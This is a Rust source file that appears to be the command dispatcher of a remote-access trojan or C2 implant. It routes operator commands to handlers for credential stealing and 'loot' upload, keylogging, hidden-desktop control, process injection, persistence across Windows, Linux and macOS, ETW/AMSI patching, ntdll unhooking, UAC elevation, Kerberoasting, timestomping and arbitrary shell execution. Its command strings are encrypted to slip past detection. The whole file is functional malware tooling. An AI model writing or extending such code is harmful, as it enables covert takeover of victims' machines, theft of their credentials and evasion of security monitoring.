//
// Command dispatch split by domain. Each submodule owns a focused set of
// commands with its own tests. The router in this file is the only place
// that maps command strings to handler functions.

pub mod config;
pub mod network;
pub mod evasion;
pub mod execution;
pub mod files;
pub mod process;
pub mod lifecycle;
pub mod persistence;
pub mod interactive;

// HVNC lives in src/agent/hvnc.rs / src/agent/hvnc_hook.rs. Declared via
// #[path] (same pattern as injection::win_resolve) so the shared module
// trees stay untouched for parallel branches.
#[path = "../hvnc.rs"]
pub mod hvnc;
#[path = "../hvnc_hook.rs"]
pub mod hvnc_hook;

use std::sync::{Arc, Mutex};
use tokio::sync::mpsc;

use crate::common::{CommandResponse, SecuredCommand};
use crate::agent::scripting::ExtensionManager;
use crate::agent::pivot::PivotManager;
use crate::agent::jobs::JobManager;
use crate::strcrypt_rt;
use strcrypt::aes_str;

// ── Shared types ───────────────────────────────────────────────────────

pub struct HandlerContext {
    pub proxy_handle: Arc<Mutex<Option<tokio::task::AbortHandle>>>,
    pub rportfwd_handles: Arc<Mutex<Vec<RportfwdHandle>>>,
    pub ext_manager: Arc<Mutex<ExtensionManager>>,
    pub job_manager: Arc<Mutex<JobManager>>,
    pub c2_host: String,
    pub tx: mpsc::Sender<Vec<u8>>,
    pub pivot_mgr: Arc<tokio::sync::Mutex<PivotManager>>,
    /// Server ed25519 verify key from the build config; authenticates
    /// self-update manifests (same key that signs SecuredCommands).
    pub verify_key: ed25519_dalek::VerifyingKey,
    /// Build id, needed by the self-update handler for status reporting.
    pub build_id: String,
}

/// Tracks a single active reverse port forward on the agent side.
pub struct RportfwdHandle {
    pub server_port: u16,
    pub target_host: String,
    pub target_port: u16,
    pub abort: tokio::task::AbortHandle,
}

pub enum AgentAction {
    UpdateConfig(u64, u32, u32),
    UpdateFallback(crate::common::FallbackConfig),
    SetMode(bool),
    None,
}

/// Internal result type so handlers that send their own responses
/// (e.g. recursive download) don't cause a duplicate send.
pub(crate) enum DispatchResult {
    Reply(String, String, i32, AgentAction),
    AlreadySent(AgentAction),
}

// ── Safe mutex access ──────────────────────────────────────────────────

macro_rules! lock_or_action {
    ($mutex:expr, $name:expr) => {
        match $mutex.lock() {
            Ok(guard) => guard,
            Err(_) => {
                return DispatchResult::Reply(
                    String::new(), format!("{}: {} {}", aes_str!("Internal"), $name, aes_str!("lock poisoned")), 1, AgentAction::None
                );
            }
        }
    };
}

// Re-export macros for submodules
pub(crate) use lock_or_action;

// Keylogger capture exists only on Windows; the stub strings from
// keylogger::start()/stop() elsewhere are failures, so they go out on the
// error channel with a non-zero exit code rather than as a success reply.
#[cfg(target_os = "windows")]
fn keylogger_reply(msg: String) -> DispatchResult {
    DispatchResult::Reply(msg, String::new(), 0, AgentAction::None)
}

#[cfg(not(target_os = "windows"))]
fn keylogger_reply(msg: String) -> DispatchResult {
    DispatchResult::Reply(String::new(), msg, 1, AgentAction::None)
}

pub(crate) fn wrap_result(r: Result<String, String>) -> DispatchResult {
    match r {
        Ok(msg) => DispatchResult::Reply(msg, String::new(), 0, AgentAction::None),
        Err(e)  => DispatchResult::Reply(String::new(), e, 1, AgentAction::None),
    }
}

// ── Public dispatch entry point ────────────────────────────────────────

pub async fn dispatch(ctx: &HandlerContext, msg: SecuredCommand) -> AgentAction {
    let req_id = msg.counter;
    let cmd = &msg.command;

    let result = route(ctx, cmd, req_id).await;

    match result {
        DispatchResult::Reply(output, error, exit_code, action) => {
            let resp = CommandResponse { request_id: req_id, output, error, exit_code };
            if let Ok(data) = serde_json::to_vec(&resp) {
                let _ = ctx.tx.send(data).await;
            }
            action
        }
        DispatchResult::AlreadySent(action) => action,
    }
}

// ── Command router ─────────────────────────────────────────────────────
//
// Each arm delegates to a focused submodule. The router itself does no
// business logic - it is a pure command-string -> handler mapping.

async fn route(ctx: &HandlerContext, cmd: &str, req_id: u64) -> DispatchResult {
    // ── Config & Mode ──────────────────────────────────────────────
    if let Some(args) = cmd.strip_prefix(&aes_str!("sleep ")) {
        return config::handle_sleep(args);
    }
    if cmd == aes_str!("beacon:mode active") {
        return config::handle_beacon_mode(true);
    }
    if cmd == aes_str!("beacon:mode passive") {
        return config::handle_beacon_mode(false);
    }
    if cmd == aes_str!("fallback:config") {
        return config::handle_fallback_config();
    }
    if let Some(args) = cmd.strip_prefix(&aes_str!("fallback:push|")) {
        return config::handle_fallback_push(args);
    }

    // ── Jobs ───────────────────────────────────────────────────────
    if cmd == aes_str!("jobs:list") {
        let info = lock_or_action!(ctx.job_manager, aes_str!("job_manager")).list_json();
        return DispatchResult::Reply(info, String::new(), 0, AgentAction::None);
    }
    if let Some(args) = cmd.strip_prefix(&aes_str!("jobs:kill ")) {
        let id = args.trim().parse::<u32>().unwrap_or(0);
        let msg = lock_or_action!(ctx.job_manager, aes_str!("job_manager")).kill(id);
        return DispatchResult::Reply(msg, String::new(), 0, AgentAction::None);
    }
    if cmd == aes_str!("jobs:purge") {
        let n = lock_or_action!(ctx.job_manager, aes_str!("job_manager")).purge_completed();
        return DispatchResult::Reply(format!("{} {} {}", aes_str!("Purged"), n, aes_str!("finished jobs")), String::new(), 0, AgentAction::None);
    }

    // ── HVNC (hidden virtual desktop) ────────────────────────────
    if let Some(r) = hvnc::route(ctx, cmd, req_id).await {
        return r;
    }

    // ── Network (pivot, proxy, rportfwd) ───────────────────────────
    if let Some(args) = cmd.strip_prefix(&aes_str!("pivot:listener_tcp ")) {
        return network::handle_pivot_tcp(ctx, args).await;
    }
    if let Some(args) = cmd.strip_prefix(&aes_str!("pivot:listener_smb ")) {
        return network::handle_pivot_smb(ctx, args).await;
    }
    if cmd == aes_str!("pivot:list") {
        return network::handle_pivot_list(ctx).await;
    }
    if let Some(args) = cmd.strip_prefix(&aes_str!("pivot:stop ")) {
        return network::handle_pivot_stop(ctx, args).await;
    }
    if cmd.starts_with(&aes_str!("proxy:start ")) {
        let (o, e, c) = network::handle_proxy_start(ctx, cmd, req_id).await;
        return DispatchResult::Reply(o, e, c, AgentAction::None);
    }
    if cmd == aes_str!("proxy:stop") {
        let (o, e, c) = network::handle_proxy_stop(ctx);
        return DispatchResult::Reply(o, e, c, AgentAction::None);
    }
    if cmd.starts_with(&aes_str!("rportfwd:start ")) {
        return network::handle_rportfwd_start(ctx, cmd).await;
    }
    if cmd.starts_with(&aes_str!("rportfwd:stop ")) {
        return network::handle_rportfwd_stop(ctx, cmd);
    }
    if cmd == aes_str!("rportfwd:list") {
        return network::handle_rportfwd_list(ctx);
    }

    // ── Evasion ────────────────────────────────────────────────────
    if cmd == aes_str!("evasion:patch_etw")          { return evasion::handle_patch_etw(); }
    if cmd == aes_str!("evasion:patch_amsi")         { return evasion::handle_patch_amsi(); }
    if cmd == aes_str!("evasion:unhook_ntdll")       { return evasion::handle_unhook_ntdll(); }
    if cmd == aes_str!("evasion:patch_all")          { return evasion::handle_patch_all(); }
    if cmd == aes_str!("evasion:syscall_check")      { return evasion::handle_syscall_check(); }
    if cmd == aes_str!("evasion:encrypt_heap_aes")   { return evasion::handle_encrypt_heap_aes(); }
    if cmd == aes_str!("evasion:decrypt_heap_aes")   { return evasion::handle_decrypt_heap_aes(); }

    // ── Persistence ────────────────────────────────────────────────
    if cmd == aes_str!("persist:list") { return persistence::handle_list(); }
    if cmd == aes_str!("persist:cleanup") { return persistence::handle_cleanup().await; }

    // Windows
    if let Some(a) = cmd.strip_prefix(&aes_str!("persist:run_hklm_remove ")) { return persistence::handle_run_hklm_remove(a); }
    if let Some(a) = cmd.strip_prefix(&aes_str!("persist:run_hklm "))        { return persistence::handle_run_hklm(a); }
    if let Some(a) = cmd.strip_prefix(&aes_str!("persist:run_remove "))      { return persistence::handle_run_remove(a); }
    if let Some(a) = cmd.strip_prefix(&aes_str!("persist:run "))             { return persistence::handle_run(a); }
    if let Some(a) = cmd.strip_prefix(&aes_str!("persist:task_remove "))     { return persistence::handle_task_remove(a); }
    if let Some(a) = cmd.strip_prefix(&aes_str!("persist:task "))            { return persistence::handle_task(a); }
    if let Some(a) = cmd.strip_prefix(&aes_str!("persist:startup_remove "))  { return persistence::handle_startup_remove(a); }
    if let Some(a) = cmd.strip_prefix(&aes_str!("persist:startup "))         { return persistence::handle_startup(a); }

    // Linux
    if let Some(a) = cmd.strip_prefix(&aes_str!("persist:systemd_remove "))  { return persistence::handle_systemd_remove(a); }
    if let Some(a) = cmd.strip_prefix(&aes_str!("persist:systemd "))         { return persistence::handle_systemd(a); }
    if let Some(a) = cmd.strip_prefix(&aes_str!("persist:profile_remove "))  { return persistence::handle_profile_remove(a); }
    if let Some(a) = cmd.strip_prefix(&aes_str!("persist:profile "))         { return persistence::handle_profile(a); }

    // macOS
    if let Some(a) = cmd.strip_prefix(&aes_str!("persist:launchagent_remove ")) { return persistence::handle_launchagent_remove(a); }
    if let Some(a) = cmd.strip_prefix(&aes_str!("persist:launchagent "))        { return persistence::handle_launchagent(a); }

    // Cross-platform cron (Linux and macOS share the command name; platform
    // dispatch happens inside the handler via cfg gates in mod.rs)
    if let Some(a) = cmd.strip_prefix(&aes_str!("persist:cron_remove ")) {
        #[cfg(target_os = "linux")]   { return persistence::handle_cron_linux_remove(a); }
        #[cfg(target_os = "macos")]   { return persistence::handle_cron_macos_remove(a); }
        #[cfg(not(any(target_os = "linux", target_os = "macos")))]
        return wrap_result(Err::<String, String>(aes_str!("persist:cron is Linux/macOS only")));
    }
    if let Some(a) = cmd.strip_prefix(&aes_str!("persist:cron ")) {
        #[cfg(target_os = "linux")]   { return persistence::handle_cron_linux(a); }
        #[cfg(target_os = "macos")]   { return persistence::handle_cron_macos(a); }
        #[cfg(not(any(target_os = "linux", target_os = "macos")))]
        return wrap_result(Err::<String, String>(aes_str!("persist:cron is Linux/macOS only")));
    }

    // ── Execution (inmem, extensions, shell) ───────────────────────
    if let Some(shell_cmd) = cmd.strip_prefix(&aes_str!("bg ")) {
        return execution::handle_bg(ctx, shell_cmd, req_id);
    }

    // ── Interactive access (PTY shell, screen stream, input) ───────
    if let Some(args) = cmd.strip_prefix(&aes_str!("shell:pty_open ")) {
        return interactive::handle_pty_open(ctx, args, req_id);
    }
    if cmd == aes_str!("shell:pty_list") {
        return interactive::handle_pty_list();
    }
    if let Some(args) = cmd.strip_prefix(&aes_str!("shell:pty_write ")) {
        return interactive::handle_pty_write(args);
    }
    if let Some(args) = cmd.strip_prefix(&aes_str!("shell:pty_resize ")) {
        return interactive::handle_pty_resize(args);
    }
    if let Some(args) = cmd.strip_prefix(&aes_str!("shell:pty_close ")) {
        return interactive::handle_pty_close(args);
    }
    if let Some(args) = cmd.strip_prefix(&aes_str!("stream:start ")) {
        return interactive::handle_stream_start(ctx, args, req_id);
    }
    if let Some(args) = cmd.strip_prefix(&aes_str!("stream:stop ")) {
        return interactive::handle_stream_stop(args);
    }
    if cmd == aes_str!("stream:list") {
        return interactive::handle_stream_list();
    }
    if let Some(args) = cmd.strip_prefix(&aes_str!("input:mouse ")) {
        return interactive::handle_input_event(args);
    }
    if let Some(args) = cmd.strip_prefix(&aes_str!("input:key ")) {
        return interactive::handle_input_event(args);
    }
    if cmd == aes_str!("clipboard:get") {
        return interactive::handle_clipboard_get();
    }
    if let Some(args) = cmd.strip_prefix(&aes_str!("clipboard:set ")) {
        return interactive::handle_clipboard_set(args);
    }

    // Timed keylog capture (default 10 min): hook lives on its own
    // thread, capture + upload run on a dedicated std thread so the
    // command loop never stalls.
    if cmd == aes_str!("keylog:timed") {
        return interactive::handle_keylog_timed(ctx, "", req_id);
    }
    if let Some(args) = cmd.strip_prefix(&aes_str!("keylog:timed ")) {
        return interactive::handle_keylog_timed(ctx, args, req_id);
    }
    // Credential collection into the server loot store.
    if cmd == aes_str!("loot:creds") {
        return interactive::handle_loot_creds(ctx, req_id);
    }

    if cmd.starts_with(&aes_str!("ext:load "))     { return execution::handle_extension_bg(ctx, cmd, req_id); }
    if cmd.starts_with(&aes_str!("inmem:pe "))     { return execution::handle_load_pe(ctx, cmd, req_id); }
    if cmd.starts_with(&aes_str!("inmem:bof "))    { return execution::handle_run_bof(ctx, cmd, req_id); }
    if cmd.starts_with(&aes_str!("inmem:dotnet ")) {
        let (o, e, c) = execution::handle_run_dotnet(cmd);
        return DispatchResult::Reply(o, e, c, AgentAction::None);
    }

    // ── Files & Artifacts ──────────────────────────────────────────
    if cmd.starts_with(&aes_str!("timestomp:set "))      { return files::handle_timestomp_set(cmd); }
    if cmd.starts_with(&aes_str!("timestomp "))           { return files::handle_timestomp(cmd); }
    if let Some(path) = cmd.strip_prefix(&aes_str!("secure_delete ")) {
        return wrap_result(crate::agent::artifacts::secure_delete(path));
    }
    if cmd.starts_with(&aes_str!("ads:write "))  { return files::handle_ads_write(cmd); }
    if cmd.starts_with(&aes_str!("ads:read "))   { return files::handle_ads_read(cmd); }
    if cmd == aes_str!("ads:list") {
        // Bare verb, no path: fail loudly instead of falling through to
        // the unknown-command path.
        return DispatchResult::Reply(String::new(), aes_str!("Usage: ads:list <path>"), 1, AgentAction::None);
    }
    if let Some(path) = cmd.strip_prefix(&aes_str!("ads:list ")) { return files::handle_ads_list(path); }
    if cmd.starts_with(&aes_str!("file:read_recursive|")) {
        files::handle_recursive_download(ctx, cmd, req_id).await;
        return DispatchResult::AlreadySent(AgentAction::None);
    }
    if cmd.starts_with(&aes_str!("file:write|")) {
        let (o, e, c) = files::handle_file_write(cmd);
        return DispatchResult::Reply(o, e, c, AgentAction::None);
    }
    if cmd.starts_with(&aes_str!("file:write_chunk|")) {
        let (o, e, c) = files::handle_file_write_chunked(cmd);
        return DispatchResult::Reply(o, e, c, AgentAction::None);
    }
    if cmd.starts_with(&aes_str!("file:read|")) {
        // For files >= 50 MB, switch to chunked transfer automatically.
        // This avoids the 500 MB cap in read_file_to_b64 and keeps each
        // HTTP payload to ~10 MB regardless of total file size.
        // Small files still use the inline file:data path so their content
        // appears directly in the terminal.
        let path = &cmd[aes_str!("file:read|").len()..];
        let size = std::fs::metadata(path).map(|m| m.len()).unwrap_or(0);
        if size >= 50 * 1024 * 1024 {
            files::handle_file_download_chunked(ctx, cmd, req_id).await;
            return DispatchResult::AlreadySent(AgentAction::None);
        }
        let (o, e, c) = files::handle_file_read(cmd);
        return DispatchResult::Reply(o, e, c, AgentAction::None);
    }
    if let Some(path) = cmd.strip_prefix(&aes_str!("fs:ls ")) {
        return DispatchResult::Reply(
            crate::agent::scripting::get_directory_json(path), String::new(), 0, AgentAction::None,
        );
    }

    // ── Process (injection, migration, keylogger) ──────────────────
    if cmd.starts_with(&aes_str!("proc:inject ")) {
        let (o, e, c) = process::handle_injection(cmd.to_string()).await;
        return DispatchResult::Reply(o, e, c, AgentAction::None);
    }
    if let Some(args) = cmd.strip_prefix(&aes_str!("migrate:spawn "))  { return process::handle_migrate_spawn(ctx, args, req_id); }
    if let Some(args) = cmd.strip_prefix(&aes_str!("migrate:inject ")) { return process::handle_migrate_inject(ctx, args, req_id); }
    if cmd == aes_str!("stealer:collect") {
        // Stealer collection streamed through the job system exactly like
        // keylogger:dump: JOB_STREAM chunks render live, and JOB_FINAL
        // carries the STEALER_DUMP marker the server ingests into
        // output/stealer/logs (extract_dump_payload unwraps the wrapper).
        // The blocking collector + uploader run on spawn_blocking (main
        // runtime), where upload_dir_blocking's blocking_send is legal.
        let tx = ctx.tx.clone();
        let job_id = lock_or_action!(ctx.job_manager, aes_str!("job_manager")).spawn(
            aes_str!("stealer collect").to_string(),
            req_id,
            move |sink| async move {
                let dump = tokio::task::spawn_blocking(move || {
                    crate::agent::loot::collect_stealer_blocking(&tx, req_id)
                }).await.unwrap_or_default();
                if dump.is_empty() {
                    sink.send_chunk(&aes_str!("(no credentials found)")).await;
                    (String::new(), String::new(), 0)
                } else {
                    sink.send_lines(&dump).await;
                    (dump, String::new(), 0)
                }
            },
        );
        return DispatchResult::Reply(
            format!("{} {} {}", aes_str!("Job"), job_id, aes_str!("started (stealer collect)")),
            String::new(), 0, AgentAction::None);
    }
    if cmd == aes_str!("keylogger:start") { return keylogger_reply(crate::agent::keylogger::start()); }
    if cmd == aes_str!("keylogger:stop")  { return keylogger_reply(crate::agent::keylogger::stop()); }
    if cmd == aes_str!("keylogger:dump") {
        // Stream the dump through the job system (JOB_STREAM chunks rendered
        // live server-side) instead of one monolithic batch reply. The final
        // output keeps the KEYLOG_DUMP: marker - process_response extracts it
        // from the JOB_FINAL:<req_id>| wrapper identically to a plain reply.
        let job_id = lock_or_action!(ctx.job_manager, aes_str!("job_manager")).spawn(
            aes_str!("keylogger dump").to_string(),
            req_id,
            move |sink| async move {
                let logs = tokio::task::spawn_blocking(crate::agent::keylogger::get_logs)
                    .await.unwrap_or_default();
                if logs.is_empty() {
                    sink.send_chunk(&aes_str!("(Buffer Empty)")).await;
                    (String::new(), String::new(), 0)
                } else {
                    sink.send_lines(&logs).await;
                    (logs, String::new(), 0)
                }
            },
        );
        return DispatchResult::Reply(
            format!("{} {} {}", aes_str!("Job"), job_id, aes_str!("started (keylog dump)")),
            String::new(), 0, AgentAction::None);
    }

    // ── Lifecycle ──────────────────────────────────────────────────
    if cmd == aes_str!("sys:die") {
        return lifecycle::handle_self_destruct(ctx, req_id).await;
    }

    // ── Dependency system ──────────────────────────────────────────
    if cmd.starts_with(&aes_str!("dep_")) {
        return crate::agent::deps::handle_dep_command(cmd, req_id);
    }
    // ── fix/dep-content: operator-facing dep commands (dep:*) ──────
    // Alias layer over the F1 dep_* wire commands so the panel, the API
    // and the interactive operator share one story; the server passes
    // these through like any other session command.
    if cmd == aes_str!("dep:list") {
        return crate::agent::deps::handle_dep_command(&aes_str!("dep_list"), req_id);
    }
    if let Some(a) = cmd.strip_prefix(&aes_str!("dep:preload ")) {
        return crate::agent::deps::handle_dep_command(
            &format!("{}{}", aes_str!("dep_fetch "), a.trim()), req_id);
    }
    if let Some(a) = cmd.strip_prefix(&aes_str!("dep:purge ")) {
        return crate::agent::deps::handle_dep_command(
            &format!("{}{}", aes_str!("dep_purge "), a.trim()), req_id);
    }
    // ── end fix/dep-content ────────────────────────────────────────
    // ── A6: lifecycle + evasion additions ────
    if cmd == aes_str!("gate:status") {
        return lifecycle::handle_gate_status(ctx, req_id).await;
    }
    if cmd == aes_str!("dormancy:status") {
        return lifecycle::handle_dormancy("status", ctx, req_id).await;
    }
    if cmd == aes_str!("dormancy:wake") {
        return lifecycle::handle_dormancy("wake", ctx, req_id).await;
    }
    if let Some(a) = cmd.strip_prefix(&aes_str!("dormancy:sleep ")) {
        return lifecycle::handle_dormancy(&format!("{}{}", aes_str!("sleep "), a), ctx, req_id).await;
    }
    if cmd == aes_str!("elevate:status") {
        return lifecycle::handle_elevate("status", ctx, req_id).await;
    }
    if let Some(a) = cmd.strip_prefix(&aes_str!("elevate:token ")) {
        return lifecycle::handle_elevate(&format!("{}{}", aes_str!("token "), a), ctx, req_id).await;
    }
    if let Some(a) = cmd.strip_prefix(&aes_str!("elevate:runas ")) {
        return lifecycle::handle_elevate(&format!("{}{}", aes_str!("runas "), a), ctx, req_id).await;
    }
    if let Some(a) = cmd.strip_prefix(&aes_str!("elevate:uac ")) {
        return lifecycle::handle_elevate(&format!("{}{}", aes_str!("uac "), a), ctx, req_id).await;
    }
    if let Some(a) = cmd.strip_prefix(&aes_str!("elevate:auto ")) {
        return lifecycle::handle_elevate(&format!("{}{}", aes_str!("auto "), a), ctx, req_id).await;
    }
    if cmd == aes_str!("evasion:antidebug") {
        let report = crate::agent::evasion::anti_debug_battery();
        let mut out = report.summary();
        if !report.sandbox_artifacts.is_empty() {
            out.push_str(&format!("\n{}", report.sandbox_artifacts.join("\n")));
        }
        return DispatchResult::Reply(out, String::new(), 0, AgentAction::None);
    }
    if cmd == aes_str!("evasion:restore_etw") {
        return match crate::agent::evasion::restore_etw() {
            Ok(m) => DispatchResult::Reply(m, String::new(), 0, AgentAction::None),
            Err(e) => DispatchResult::Reply(String::new(), e, 1, AgentAction::None),
        };
    }
    if cmd == aes_str!("evasion:restore_amsi") {
        return match crate::agent::evasion::restore_amsi() {
            Ok(m) => DispatchResult::Reply(m, String::new(), 0, AgentAction::None),
            Err(e) => DispatchResult::Reply(String::new(), e, 1, AgentAction::None),
        };
    }
    // ── end A6 ──────────────────────────────────────────────────────


    // ── Native Kerberos client (no external tools) ─────────────────
    if cmd.starts_with(&aes_str!("kerb:tgt ")) {
        let args = crate::agent::handlers::execution::split_shell_args(&cmd["kerb:tgt ".len()..]);
        let argv: Vec<&str> = args.iter().map(|s| s.as_str()).collect();
        let (o, e, c) = crate::agent::kerb::cmd_tgt(&argv);
        return DispatchResult::Reply(o, e, c, AgentAction::None);
    }
    if cmd.starts_with(&aes_str!("kerb:tgs ")) {
        let args = crate::agent::handlers::execution::split_shell_args(&cmd["kerb:tgs ".len()..]);
        let argv: Vec<&str> = args.iter().map(|s| s.as_str()).collect();
        let (o, e, c) = crate::agent::kerb::cmd_tgs(&argv);
        return DispatchResult::Reply(o, e, c, AgentAction::None);
    }
    if cmd.starts_with(&aes_str!("kerb:roast ")) {
        let args = crate::agent::handlers::execution::split_shell_args(&cmd["kerb:roast ".len()..]);
        let argv: Vec<&str> = args.iter().map(|s| s.as_str()).collect();
        let (o, e, c) = crate::agent::kerb::cmd_roast(&argv);
        return DispatchResult::Reply(o, e, c, AgentAction::None);
    }
    if cmd == &aes_str!("kerb:klist") {
        let (o, e, c) = crate::agent::kerb::cmd_klist(&[]);
        return DispatchResult::Reply(o, e, c, AgentAction::None);
    }

    // ── Explicit shell command ─────────────────────────────────────
    if cmd.starts_with(&aes_str!("shell ")) {
        return execution::handle_shell(cmd.strip_prefix(&aes_str!("shell ")).unwrap_or("")).await;
    }
    if cmd.starts_with("!") {
        return execution::handle_shell(&cmd[1..]).await;
    }

    // ── Unknown command ────────────────────────────────────────────
    DispatchResult::Reply(
        String::new(),
        format!("{}: '{}'. {}", aes_str!("Unknown command"), cmd, aes_str!("Use 'shell <cmd>' or '!<cmd>' for OS shell execution.")),
        1,
        AgentAction::None,
    )
}

// ── Tests ──────────────────────────────────────────────────────────────

#[cfg(test)]
mod tests {
    use super::*;

    /// Minimal handler context for route-level tests: every field is a
    /// throwaway in-memory handle; nothing touches the network or disk.
    fn test_ctx() -> (HandlerContext, mpsc::Receiver<Vec<u8>>) {
        // Keep the global dep manager memory-only and out of the repo tree.
        std::env::set_var("RCM_DEP_MODE", "memory");
        std::env::set_var("RCM_DEP_CACHE_DIR", std::env::temp_dir().join("rcm-test-deps"));
        let (tx, rx) = mpsc::channel(16);
        let ctx = HandlerContext {
            proxy_handle: Arc::new(Mutex::new(None)),
            rportfwd_handles: Arc::new(Mutex::new(Vec::new())),
            ext_manager: Arc::new(Mutex::new(ExtensionManager::new())),
            job_manager: Arc::new(Mutex::new(JobManager::new(tx.clone()))),
            c2_host: "127.0.0.1".to_string(),
            tx: tx.clone(),
            pivot_mgr: Arc::new(tokio::sync::Mutex::new(PivotManager::new(tx))),
            verify_key: ed25519_dalek::SigningKey::from_bytes(&[7u8; 32]).verifying_key(),
            build_id: "test-build".to_string(),
        };
        (ctx, rx)
    }

    async fn reply_of(ctx: &HandlerContext, cmd: &str) -> (String, String, i32) {
        match route(ctx, cmd, 1).await {
            DispatchResult::Reply(o, e, c, _) => (o, e, c),
            DispatchResult::AlreadySent(_) => panic!("{}: expected a plain reply", cmd),
        }
    }

    // ── fix/dep-content: operator dep command routing ────────────────

    #[tokio::test]
    async fn dep_list_routes_to_manager_json() {
        let (ctx, _rx) = test_ctx();
        let (out, err, code) = reply_of(&ctx, "dep:list").await;
        assert_eq!(code, 0, "dep:list failed: {}", err);
        let v: serde_json::Value = serde_json::from_str(&out).expect("dep:list must return JSON");
        assert!(v.get("dep_abi").is_some(), "dep_abi missing: {}", out);
        assert!(v.get("installed").is_some());
        assert!(v.get("cached").is_some());
    }

    #[tokio::test]
    async fn dep_preload_enqueues_fetch_request() {
        let (ctx, _rx) = test_ctx();
        let (out, err, code) = reply_of(&ctx, "dep:preload psrunner").await;
        assert_eq!(code, 0, "dep:preload failed: {}", err);
        assert!(out.contains("psrunner"), "fetch request names the dep: {}", out);
        // Invalid dep ids are rejected with a non-zero exit code.
        let (_o, e, c) = reply_of(&ctx, "dep:preload Bad Id!").await;
        assert_eq!(c, 1);
        assert!(e.contains("invalid dep id"), "{}", e);
    }

    #[tokio::test]
    async fn dep_purge_routes_and_reports_absent_dep() {
        let (ctx, _rx) = test_ctx();
        // Purging a dep that was never installed is a no-op success that
        // says so (exit code 0 keeps the panel story uniform).
        let (out, _err, code) = reply_of(&ctx, "dep:purge nosuchdep").await;
        assert_eq!(code, 0);
        assert!(out.contains("nosuchdep"), "purge reply names the dep: {}", out);
        // Invalid ids are refused before reaching the store.
        let (_o, _e, c) = reply_of(&ctx, "dep:purge ../evil").await;
        assert_eq!(c, 1);
    }
}
